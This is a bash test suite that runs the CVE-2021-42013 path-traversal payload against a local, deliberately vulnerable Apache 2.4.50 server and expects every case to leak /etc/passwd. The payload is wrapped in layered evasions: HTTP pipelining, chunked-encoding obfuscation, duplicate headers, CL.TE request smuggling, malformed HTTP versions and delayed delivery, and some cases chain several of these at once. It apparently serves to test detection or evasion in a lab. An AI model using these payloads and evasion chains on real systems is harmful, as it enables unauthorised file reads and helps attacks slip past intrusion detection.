#!/bin/bash
# CHAINED EVASION APPLICATION — all-leak suite.
#
# Same chained-application theme as run_tests.sh: every case layers the evasion
# of a source folder ON TOP of the base pipelining carrier (and, in the final
# section, chains three or four techniques at once) — and every case MUST leak
# /etc/passwd from the vulnerable Apache 2.4.50 (CVE-2021-42013) target.
set -u
DIR=test_chain_all
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
LARGE=$(head -c 2000 < /dev/zero | tr '\0' 'A')
REQ="$DIR/_req"

g11()      { printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$1" "$PORT"; }
gclose()   { printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$1" "$PORT"; }
g10()      { printf 'GET %s HTTP/1.0\r\nHost: localhost:%s\r\n\r\n' "$1" "$PORT"; }
g10k()     { printf 'GET %s HTTP/1.0\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$1" "$PORT"; }
g12()      { printf 'GET %s HTTP/1.2\r\nHost: localhost:%s\r\n\r\n' "$1" "$PORT"; }
g_nover()  { printf 'GET %s\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$1" "$PORT"; }
g_abs()    { printf 'GET http://localhost:%s%s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT" "$1" "$PORT"; }
chunked_mal() { printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\n%s\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT" "$1"; printf '%s' "$2"; }
post_clte() { printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: %s\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT" "$1"; }
# post_clte_ver <version> <connection> — CL.TE frame with a manipulated HTTP
# version token so smuggling chains together with request-line evasion.
post_clte_ver() { printf 'POST %s %s\r\nHost: localhost:%s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: %s\r\n\r\n0\r\n\r\n' "$TARGET" "$1" "$PORT" "$2"; }
post_te_ka() { printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT"; }

echo "== 1. Base Pipelining Carrier (from Basic HTTP Pipelining Evasion) =="
: > "$REQ"; build_req "$REQ" GET /; build_req "$REQ" GET "$TARGET"
pipe_case a1_clean_mal "$REQ"
: > "$REQ"; for i in 1 2 3; do build_req "$REQ" GET /; done; build_req "$REQ" GET "$TARGET"
pipe_case a1_three_clean_mal "$REQ"
: > "$REQ"; build_req "$REQ" GET /; build_req "$REQ" POST "$TARGET" ABCD; build_req "$REQ" GET /
pipe_case a1_mal_cl_body_mid "$REQ"
: > "$REQ"; build_req "$REQ" POST / "$LARGE"; build_req "$REQ" GET "$TARGET"
pipe_case a1_large_then_mal "$REQ"

echo "== 2. Chained: Pipelining + Chunked Transfer-Encoding Abuse (from Chunked Transfer Encoding Abuse) =="
: > "$REQ"; g11 / >> "$REQ"; chunked_mal 'Transfer-Encoding: chunked' $'4;ext=1\r\nABCD\r\n0\r\n\r\n' >> "$REQ"; g11 / >> "$REQ"
pipe_case a2_chunked_ext_mid "$REQ"
: > "$REQ"; g11 / >> "$REQ"; chunked_mal 'Transfer-Encoding: CHUNKED' $'0\r\n\r\n' >> "$REQ"; g11 / >> "$REQ"
pipe_case a2_chunked_te_upper "$REQ"
: > "$REQ"; g11 / >> "$REQ"; chunked_mal 'Transfer-Encoding: chunked' $'a\r\nABCDEFGHIJ\r\n0\r\n\r\n' >> "$REQ"; g11 / >> "$REQ"
pipe_case a2_chunked_hex_lower "$REQ"
: > "$REQ"; g11 / >> "$REQ"; chunked_mal 'Transfer-Encoding: chunked' $'1\r\nA\r\n1\r\nB\r\n1\r\nC\r\n1\r\nD\r\n0\r\n\r\n' >> "$REQ"; g11 / >> "$REQ"
pipe_case a2_chunked_single_bytes "$REQ"
: > "$REQ"; g11 / >> "$REQ"; chunked_mal 'Transfer-Encoding: chunked' $'0\r\nX-Trailer: v\r\n\r\n' >> "$REQ"
pipe_case a2_chunked_trailer_last "$REQ"

echo "== 3. Chained: Pipelining + Header Ambiguity (from HTTP Header Ambiguity & Parsing Evasion) =="
: > "$REQ"; g11 / >> "$REQ"
printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT" >> "$REQ"
pipe_case a3_dup_connection "$REQ"
: > "$REQ"; g11 / >> "$REQ"
printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\ncontent-length: 0\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT" >> "$REQ"
pipe_case a3_header_case_cl_lower "$REQ"
: > "$REQ"; g11 / >> "$REQ"
printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection:  keep-alive\r\n\r\n' "$TARGET" "$PORT" >> "$REQ"
pipe_case a3_value_whitespace "$REQ"
: > "$REQ"; g11 / >> "$REQ"; post_clte close >> "$REQ"
pipe_case a3_clte_smuggle "$REQ"
: > "$REQ"; g11 / >> "$REQ"; post_te_ka >> "$REQ"; g11 /icons/ >> "$REQ"
pipe_case a3_te_only_keepalive "$REQ"

echo "== 4. Chained: Pipelining + Method/Request-Line Evasion (from HTTP Method & Request Line Evasion) =="
: > "$REQ"; g11 / >> "$REQ"; g10 "$TARGET" >> "$REQ"
pipe_case a4_ver_1_0 "$REQ"
: > "$REQ"; g11 / >> "$REQ"; printf 'GET %s HTTP/9.9\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT" >> "$REQ"
pipe_case a4_ver_9_9 "$REQ"
: > "$REQ"; g11 / >> "$REQ"; g_nover "$TARGET" >> "$REQ"
pipe_case a4_ver_missing "$REQ"
: > "$REQ"; g11 / >> "$REQ"; printf 'GET %s?x=1 HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT" >> "$REQ"
pipe_case a4_query_target "$REQ"
: > "$REQ"; g11 / >> "$REQ"; g_abs "$TARGET" >> "$REQ"
pipe_case a4_absform "$REQ"

echo "== 5. Chained: Pipelining + Request-Smuggling Frames (from Pipelining Combined with Request Smuggling) =="
: > "$REQ"; g11 / >> "$REQ"; post_clte close >> "$REQ"
pipe_case a5_clte_pipelined "$REQ"
: > "$REQ"; post_clte close >> "$REQ"; gclose / >> "$REQ"
pipe_case a5_smuggled_then_clean "$REQ"
: > "$REQ"; g11 / >> "$REQ"; post_te_ka >> "$REQ"; g11 /icons/ >> "$REQ"
pipe_case a5_te_keepalive_mid "$REQ"
a5_stream() {
    g11 /
    printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"
    sleep 1
    printf '0\r\n\r\n'
}
stream_case a5_delayed_smuggle yes a5_stream

echo "== 6. Chained: Pipelining + Incomplete/Delayed Delivery (from Pipelining with Incomplete or Delayed Requests) =="
HDR=$'GET / HTTP/1.1\r\nHost: localhost:8080\r\nConnection: keep-alive\r\n\r\n'
slow_case a6_slow_headers "$HDR" 0.05 yes
a6_delay() {
    printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close' "$TARGET" "$PORT"
    sleep 3
    printf '\r\n\r\n'
}
stream_case a6_delayed_crlf yes a6_delay
: > "$REQ"; g11 "$TARGET" >> "$REQ"; printf 'GET / HTTP/1.1\r\nHost: loca' >> "$REQ"
pipe_case a6_mal_then_incomplete "$REQ"

echo "== 7. Chained: Pipelining + Malformed First Request (from Pipelining with Malformed First Request) =="
pipe_mal_case a7_put_then_mal     $'PUT / HTTP/1.1\r\nHost: localhost:8080\r\nConnection: keep-alive\r\n\r\n' yes
pipe_mal_case a7_options_then_mal $'OPTIONS / HTTP/1.1\r\nHost: localhost:8080\r\nConnection: keep-alive\r\n\r\n' yes
pipe_mal_case a7_ver_9_9_then_mal $'GET / HTTP/9.9\r\nHost: localhost:8080\r\nConnection: keep-alive\r\n\r\n' yes

echo "== 8. Chained: Pipelining + Mixed HTTP Versions (from Pipelining with Mixed HTTP Versions) =="
: > "$REQ"; g11 / >> "$REQ"; g10 "$TARGET" >> "$REQ"
pipe_case a8_11_then_10_mal "$REQ"
: > "$REQ"; g10k / >> "$REQ"; g11 "$TARGET" >> "$REQ"
pipe_case a8_10_ka_then_11_mal "$REQ"
: > "$REQ"; g11 / >> "$REQ"; g12 "$TARGET" >> "$REQ"; g11 / >> "$REQ"
pipe_case a8_12_invalid_mid "$REQ"
: > "$REQ"; g11 / >> "$REQ"; g10k / >> "$REQ"; g11 "$TARGET" >> "$REQ"; g10k / >> "$REQ"; g11 / >> "$REQ"
pipe_case a8_alternating_mixed "$REQ"

echo "== 9. Super-Chains: three or four techniques combined at once =="
# chunked TE obfuscation + chunk extension + duplicate Connection header, all
# inside the pipelining carrier (Chunked + Header Ambiguity + Pipelining).
: > "$REQ"; g11 / >> "$REQ"
printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nTransfer-Encoding: CHUNKED\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\nConnection: keep-alive\r\n\r\n4;ext=1\r\nABCD\r\n0\r\n\r\n' "$TARGET" "$PORT" >> "$REQ"
g11 / >> "$REQ"
pipe_case a9_chunked_upper_dupconn_mid "$REQ"
# HTTP/9.9 CL.TE smuggling after an HTTP/1.0 keep-alive clean request
# (Request-Smuggling + Mixed Versions + Pipelining).
: > "$REQ"; g10k / >> "$REQ"; post_clte_ver HTTP/9.9 close >> "$REQ"
pipe_case a9_clte_ver99_smuggle "$REQ"
# Slow byte-by-byte delivery of a 405 keep-alive first request, then the
# traversal (Incomplete/Delayed + Malformed First + Pipelining).
slow_case a9_slow_put_then_mal $'PUT / HTTP/1.1\r\nHost: localhost:8080\r\nConnection: keep-alive\r\n\r\n' 0.05 yes

rm -f "$REQ"
finish